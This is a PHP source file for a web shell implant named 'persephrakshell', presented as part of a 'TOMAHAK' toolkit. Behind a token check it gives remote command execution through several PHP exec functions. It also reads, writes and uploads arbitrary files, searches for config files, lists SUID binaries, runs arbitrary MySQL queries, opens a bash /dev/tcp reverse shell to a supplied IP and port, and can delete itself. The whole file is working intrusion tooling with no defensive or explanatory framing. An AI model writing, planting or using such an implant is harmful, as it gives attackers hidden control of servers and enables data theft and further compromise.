<?php
/* persephrakshell.php - TOMAHAK implant. Token baked at deploy. */
error_reporting(0); @set_time_limit(0);
header('Content-Type: application/json');

$K = '__THK_TOKEN__';
$k = $_REQUEST['k'] ?? '';
if ($K !== '__THK_TOKEN__' && !hash_equals($K, (string)$k)) {
    http_response_code(401); echo '{"e":"auth"}'; exit;
}

function j($a, $b = null) { echo json_encode(['ok' => $a, 'd' => $b]); exit; }
function cwd() { return @getcwd() ?: '.'; }

$a = $_REQUEST['a'] ?? 'info';

switch ($a) {
  case 'info':
    j(true, [
      'os' => PHP_OS, 'uname' => php_uname(), 'php' => PHP_VERSION,
      'user' => function_exists('posix_getpwuid') ? (@posix_getpwuid(posix_geteuid())['name'] ?? '?') : @get_current_user(),
      'uid' => function_exists('posix_geteuid') ? posix_geteuid() : null,
      'cwd' => cwd(), 'disable' => ini_get('disable_functions'),
      'writable' => @is_writable(cwd()), 'tmp' => sys_get_temp_dir(),
    ]);

  case 'exec':
    $c = $_REQUEST['c'] ?? 'id';
    $o = []; $r = 0;
    if (function_exists('shell_exec')) { $o[] = (string)@shell_exec($c . ' 2>&1'); }
    elseif (function_exists('exec')) { @exec($c . ' 2>&1', $o, $r); }
    elseif (function_exists('system')) { ob_start(); @system($c . ' 2>&1'); $o[] = ob_get_clean(); }
    elseif (function_exists('passthru')) { ob_start(); @passthru($c . ' 2>&1'); $o[] = ob_get_clean(); }
    elseif (function_exists('popen')) { $h = @popen($c . ' 2>&1', 'r'); while (!feof($h)) { $o[] = fgets($h); } pclose($h); }
    else { j(false, 'no exec primitive'); }
    j(true, ['out' => implode("\n", $o), 'rc' => $r]);

  case 'read':
    $p = $_REQUEST['p'] ?? ''; if (!is_file($p)) j(false, 'no file');
    $b = @file_get_contents($p); if ($b === false) j(false, 'unreadable');
    j(true, ['b64' => base64_encode($b), 'size' => strlen($b)]);

  case 'write':
    $p = $_REQUEST['p'] ?? ''; $b = base64_decode($_REQUEST['b64'] ?? '');
    $n = @file_put_contents($p, $b); j($n !== false, ['wrote' => $n, 'path' => $p]);

  case 'upload':
    if (empty($_FILES['f'])) j(false, 'no file');
    $t = rtrim($_REQUEST['d'] ?? cwd(), '/') . '/' . basename($_FILES['f']['name']);
    j(@move_uploaded_file($_FILES['f']['tmp_name'], $t), ['path' => $t, 'url' => null]);

  case 'ls':
    $p = $_REQUEST['p'] ?? cwd(); $e = @scandir($p); j($e !== false, $e ?: []);

  case 'find':
    $p = $_REQUEST['p'] ?? cwd(); $pat = $_REQUEST['pat'] ?? '*.conf';
    $o = []; $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($p, FilesystemIterator::SKIP_DOTS));
    foreach ($it as $f) { if (fnmatch($pat, $f->getFilename()) && count($o) < 200) { $o[] = $f->getPathname(); } }
    j(true, $o);

  case 'suid':
    j(true, trim((string)@shell_exec('find / -perm -4000 -type f 2>/dev/null | head -60')));

  case 'db':
    $h = $_REQUEST['h'] ?? 'localhost'; $u = $_REQUEST['u'] ?? 'root'; $p = $_REQUEST['p'] ?? ''; $q = $_REQUEST['q'] ?? '';
    if (!function_exists('mysqli_connect')) j(false, 'no mysqli');
    $m = @mysqli_connect($h, $u, $p); if (!$m) j(false, 'connect: ' . mysqli_connect_error());
    $r = @mysqli_query($m, $q); if ($r === true) j(true, 'ok');
    if (!$r) j(false, mysqli_error($m));
    $rows = []; while ($x = mysqli_fetch_assoc($r)) { $rows[] = $x; }
    j(true, $rows);

  case 'revshell':
    $ip = $_REQUEST['ip'] ?? ''; $port = (int)($_REQUEST['port'] ?? 0);
    if (!$ip || !$port) j(false, 'ip/port');
    @shell_exec("bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' > /dev/null 2>&1 &");
    j(true, "$ip:$port");

  case 'sleep': sleep((int)($_REQUEST['s'] ?? 3)); j(true, 'slept');

  case 'die': @unlink(__FILE__); j(true, 'removed');

  default: j(false, 'unknown action');
}